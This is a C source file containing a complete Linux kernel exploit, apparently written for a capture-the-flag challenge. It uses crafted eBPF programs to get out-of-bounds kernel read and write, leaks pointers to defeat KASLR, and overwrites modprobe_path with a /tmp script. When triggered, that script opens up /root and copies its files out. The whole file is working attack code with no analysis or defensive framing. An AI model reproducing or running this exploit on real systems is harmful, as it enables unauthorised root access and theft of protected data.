#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;

int bpf_(int c, union bpf_attr *a, int s) { return syscall(__NR_bpf, c, a, s); }

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {.prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n, .license = (uint64_t)"GPL"};
    return bpf_(5, &a, sizeof(a));
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d, .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

int oob_read_prog(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j2 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0x7b, 0, 7, 8, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;
    return prog_l(p, n);
}

int oob_write_prog(int64_t off, uint64_t val) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0xb7, 3, 0, 0, (int32_t)(val & 0xFFFFFFFF));
    p[n++] = I(0xb7, 4, 0, 0, (int32_t)((val >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 4, 0, 0, 32);
    p[n++] = I(0x4f, 3, 4, 0, 0);
    p[n++] = I(0x7b, 6, 3, 0, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    return prog_l(p, n);
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_read_prog(off);
    if (fd < 0) return 0;
    prog_r(fd); close(fd);
    map_l(&k, v);
    return v[1];
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_write_prog(off, val);
    if (fd < 0) return;
    prog_r(fd); close(fd);
}

/* From vmlinux analysis:
 * array_map_ops is at offset 0xc00260 from kernel base (in .rodata)
 * modprobe_path is at offset 0x10be1e0 from kernel base (in .data)
 */
#define ARRAY_MAP_OPS_OFF 0xc00260
#define MODPROBE_PATH_OFF 0x10be1e0

int main() {
    setbuf(stdout, NULL);
    printf("=== eBPF PWN ===\n");

    mfd = map_c();
    if (mfd < 0) { perror("map"); return 1; }
    printf("[+] map: %d\n", mfd);

    /* Setup trigger */
    system("echo '#!/bin/sh' > /tmp/x");
    system("echo 'chmod 777 /root' >> /tmp/x");
    system("echo 'cat /root/* > /tmp/f' >> /tmp/x");
    system("echo 'chmod 777 /tmp/*' >> /tmp/x");
    system("chmod +x /tmp/x");
    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/pwn");
    system("chmod +x /tmp/pwn");

    printf("[*] Scanning...\n");

    /* Find ops pointer (bpf_map.ops at offset 0 of bpf_map structure)
     * The value[] array is at some offset X from start of bpf_array
     * So ops is at offset -X from value[]
     *
     * ops should point to .rodata (array_map_ops)
     * With KASLR, .rodata is at kbase + 0xc00000
     * array_map_ops is at kbase + 0xc00260
     */

    uint64_t ops = 0;
    int64_t ops_off = 0;
    uint64_t heap = 0;
    int64_t heap_off = 0;

    /* Scan wider range for ops pointer */
    for (int64_t off = -0x300; off < 0; off += 8) {
        uint64_t v = arb_read(off);
        if (v == 0) continue;

        /* ops pointer should be in .rodata range
         * .rodata is 0xc00000-0xf00000 from kbase
         * With kernel addresses starting 0xffffffff8...,
         * .rodata will be 0xffffffff8.c00000+
         * Check high bits and offset range */
        uint32_t hi = v >> 32;
        uint32_t lo_hi = (v >> 20) & 0xfff;

        if (hi == 0xffffffff && lo_hi >= 0x81c && lo_hi <= 0xbff) {
            /* This looks like a .rodata pointer */
            if (ops == 0) {
                ops = v;
                ops_off = off;
                printf("[+] ops @ %ld: 0x%lx\n", off, v);
            }
        }

        /* Also track heap pointers */
        if ((v >> 44) == 0xffff8 || (v >> 44) == 0xffff9) {
            if (heap == 0) {
                heap = v;
                heap_off = off;
                printf("[+] heap @ %ld: 0x%lx\n", off, v);
            }
        }
    }

    /* Also scan positive offsets */
    for (int64_t off = 0x100; off < 0x200; off += 8) {
        uint64_t v = arb_read(off);
        if ((v >> 44) == 0xffff8 || (v >> 44) == 0xffff9) {
            if (heap == 0) {
                heap = v;
                heap_off = off;
                printf("[+] heap @ %ld: 0x%lx\n", off, v);
            }
        }
    }

    if (!ops) {
        printf("[-] No ops found\n");
        return 1;
    }

    if (!heap) {
        printf("[-] No heap, using fallback\n");
        heap = 0xffff900000000000ULL;
    }

    /* Calculate kernel base from ops pointer
     * ops points to array_map_ops at kbase + ARRAY_MAP_OPS_OFF
     */
    uint64_t kbase = ops - ARRAY_MAP_OPS_OFF;
    kbase = kbase & ~0x1fffffULL;  /* Align to 2MB KASLR slot */
    printf("[*] kbase: 0x%lx\n", kbase);

    /* modprobe_path is at kbase + MODPROBE_PATH_OFF */
    uint64_t mp_addr = kbase + MODPROBE_PATH_OFF;

    /* Our map value is near the heap pointer */
    uint64_t our_loc = heap & ~0xfffULL;
    printf("[*] our_loc: 0x%lx\n", our_loc);

    /* Calculate offset from our location to modprobe_path */
    int64_t mp_off = (int64_t)(mp_addr - our_loc);
    printf("[*] mp_addr: 0x%lx, off: 0x%lx\n", mp_addr, mp_off);

    /* Read current modprobe_path */
    uint64_t cur = arb_read(mp_off);
    char *c = (char*)&cur;
    printf("[*] cur: \"%.8s\" (0x%lx)\n", c, cur);

    if (c[0] == '/' && c[1] >= 'a' && c[1] <= 'z') {
        printf("[+] Found modprobe!\n");
        uint64_t payload = 0x0000782f706d742fULL;  /* /tmp/x */
        arb_write(mp_off, payload);

        printf("[*] Trigger...\n");
        system("/tmp/pwn 2>/dev/null");
        sleep(1);

        printf("[*] Flag:\n");
        system("cat /tmp/f 2>/dev/null");
        system("cat /root/* 2>/dev/null");
    } else {
        /* Try alternative kbase alignments */
        printf("[*] Trying alternatives...\n");
        for (int i = -4; i <= 4; i++) {
            uint64_t alt_base = kbase + i * 0x200000;
            uint64_t alt_mp = alt_base + MODPROBE_PATH_OFF;
            int64_t alt_off = (int64_t)(alt_mp - our_loc);

            cur = arb_read(alt_off);
            c = (char*)&cur;

            if (c[0] == '/' && c[1] >= 'a' && c[1] <= 'z') {
                printf("[+] Found @ alt %d: \"%.8s\"\n", i, c);
                uint64_t payload = 0x0000782f706d742fULL;
                arb_write(alt_off, payload);
                system("/tmp/pwn 2>/dev/null");
                sleep(1);
                system("cat /tmp/f 2>/dev/null");
                break;
            }
        }
    }

    printf("\n[*] Done\n");
    system("cat /tmp/f 2>/dev/null || echo 'No flag'");
    close(mfd);
    return 0;
}
